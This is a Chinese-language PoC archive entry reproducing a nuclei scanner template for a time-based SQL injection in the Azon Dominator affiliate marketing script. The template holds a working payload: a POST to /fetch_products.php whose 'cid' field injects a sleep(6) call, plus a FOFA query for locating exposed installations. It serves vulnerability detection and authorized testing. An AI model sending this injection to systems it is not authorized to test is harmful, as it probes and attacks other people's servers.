---
title: 'azon-dominator-sqli: Azon Dominator - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Azon Dominator
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/azon-dominator-sqli.yaml
biupoc_url: https://poc.biu.life/ti/ka-hfWNzAZ6x3JsGkoDOTzuZxsrt1Ozy4JbufaWSKgBH2SowRygHyAOw0QJfCDfhoGAtWIjNyPe-uUF-8rqPNGuVdA
references:
- https://www.exploit-db.com/exploits/52059
- https://blog.securelayer7.net/azon-dominator-script-sql-injection-vulnerability-alert/
- https://s4e.io/tools/azon-dominator-sql-injection
- https://www.securityhome.eu/os/linux/exploit.php?eid=16555686026682eee9be5190.39597668
- https://forum.ksec.co.uk/t/webapps-azon-dominator-affiliate-marketing-script-sql-injection/4246
- https://hackers-arise.com/poc-list/
---

# azon-dominator-sqli: Azon Dominator - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ka-hfWNzAZ6x3JsGkoDOTzuZxsrt1Ozy4JbufaWSKgBH2SowRygHyAOw0QJfCDfhoGAtWIjNyPe-uUF-8rqPNGuVdA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Azon Dominator
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Azon Dominator software is vulnerable to a sql attack at /fetch_products.php.

## PoC

```yaml
id: azon-dominator-sqli

info:
  name: Azon Dominator - SQL Injection
  author: s4e-io
  severity: high
  description: |
    Azon Dominator software is vulnerable to a sql attack at /fetch_products.php.
  reference:
    - https://www.exploit-db.com/exploits/52059
    - https://www.codester.com/items/12775/azon-dominator-affiliate-marketing-script
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: "Azon Dominator"
  tags: time-based-sqli,azon,dominator,sqli,vuln

http:
  - raw:
      - |
        @timeout: 20s
        POST /fetch_products.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        cid=1*if(now()=sysdate()%2Csleep(6)%2C0)&max_price=124&minimum_range=0&sort=112

    matchers:
      - type: dsl
        dsl:
          - "duration>=6"
          - "status_code==500"
          - 'contains_all(body, "id", "name", "save_lists.php")'
        condition: and
# digest: 490a0046304402202f509c9ccea8c47788669e07b3b0df488a5321c2dc617839de287648ebc7a41902207d504cb7a37c3441fd6a104a274ff0de5d4933e916070a77a33856e77e38bcde:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_azon-dominator-sqli-azon-dominator-sql-injection.yaml`](../../pocs/2025/2025_azon-dominator-sqli-azon-dominator-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/azon-dominator-sqli.yaml
- https://www.exploit-db.com/exploits/52059
- https://blog.securelayer7.net/azon-dominator-script-sql-injection-vulnerability-alert/
- https://s4e.io/tools/azon-dominator-sql-injection
- https://www.securityhome.eu/os/linux/exploit.php?eid=16555686026682eee9be5190.39597668
- https://forum.ksec.co.uk/t/webapps-azon-dominator-affiliate-marketing-script-sql-injection/4246
- https://hackers-arise.com/poc-list/
